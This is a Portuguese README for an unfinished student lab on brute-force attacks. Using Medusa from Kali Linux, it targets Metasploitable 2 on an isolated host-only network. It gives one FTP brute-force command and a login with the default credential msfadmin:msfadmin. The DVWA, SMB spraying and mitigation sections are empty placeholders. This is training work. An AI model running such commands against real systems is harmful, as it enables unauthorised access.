# Ataques de Força Bruta com Medusa e Kali Linux

Projeto prático desenvolvido para o desafio da DIO em ambiente isolado (`host-only`).

## 1. Ambiente do Laboratório
* **Atacante:** Kali Linux — IP: `192.168.56.103`
* **Alvo:** Metasploitable 2 — IP: `192.168.56.102`
* **Rede:** VirtualBox *Host-Only*

## 2. Wordlists Utilizadas
* [`wordlists/usuarios.txt`](wordlists/usuarios.txt)
* [`wordlists/senhas.txt`](wordlists/senhas.txt)

## 3. Cenários de Teste

### 3.1. Força Bruta em FTP
* **Comando executado:** `medusa -h 192.168.56.102 -U wordlists/usuarios.txt -P wordlists/senhas.txt -M ftp`
* **Validação de acesso:** `ftp 192.168.56.102` com credencial `msfadmin:msfadmin` (`230 Login successful.`)
* **Evidências:**
![Ataque Medusa FTP e validação](images/01-ftp-medusa-validacao.png)

### 3.2. Formulário Web (DVWA)
* **Configuração do DVWA:** `PREENCHER`
* **Comando executado:** `PREENCHER`
* **Validação de acesso:** `PREENCHER`
* **Evidências:** `adicionar prints de images/`

### 3.3. Enumeração e Password Spraying em SMB
* **Enumeração de usuários:** `PREENCHER`
* **Comando de password spraying:** `PREENCHER`
* **Validação de acesso:** `PREENCHER`
* **Evidências:** `adicionar prints de images/`

## 4. Recomendações de Mitigação
* `PREENCHER`
